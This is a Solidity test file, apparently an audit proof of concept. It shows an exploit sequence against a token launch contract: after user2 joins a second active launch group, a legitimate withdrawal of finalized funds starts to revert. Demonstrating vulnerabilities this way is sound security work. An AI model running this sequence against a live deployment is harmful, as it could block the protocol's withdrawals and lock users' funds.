// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_278_L06b2b3_r4 is ExhibitHarness {
    bytes32 constant GROUP_B = "groupB0000000000000000000000a";

    function _setupFinalizedGroup() internal returns (uint256 amt) {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cc, s);
        vm.stopPrank();

        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(r, sig);
        vm.stopPrank();

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
        return launch.getWithdrawableAmountByCurrency(address(currency));
    }

    function _createActiveGroupB() internal {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(GROUP_B, address(currency), cc, s);
        vm.stopPrank();
    }

    function _attackerParticipates() internal {
        ParticipationRequest memory r2 = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_B,
            launchParticipationId: "partB00000000000000000000000",
            userId: "userIdB0000000000000000000000",
            userAddress: user2,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig2 = _signRequest(abi.encode(r2));
        vm.startPrank(user2);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(r2, sig2);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 amt = _setupFinalizedGroup();
        _protocol(address(launch));
        _victim(testWithdrawalAddress);
        _attacker(user2);

        // Probe 1: legitimate withdrawal of finalized funds must succeed
        bytes memory data1 = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amt / 4);
        vm.prank(testWithdrawalAddress);
        bool okBefore = _probe("withdraw", address(launch), data1);
        assertTrue(okBefore, "withdraw before failed");

        // Attacker participates in a second, still-ACTIVE launch group
        _createActiveGroupB();
        _attackerParticipates();

        // Probe 2: fresh legitimate withdrawal (different amount) now reverts
        bytes memory data2 = abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amt / 2);
        vm.prank(testWithdrawalAddress);
        bool okAfter = _probe("withdraw", address(launch), data2);
        assertFalse(okAfter, "withdraw still succeeded after attack");
    }
}
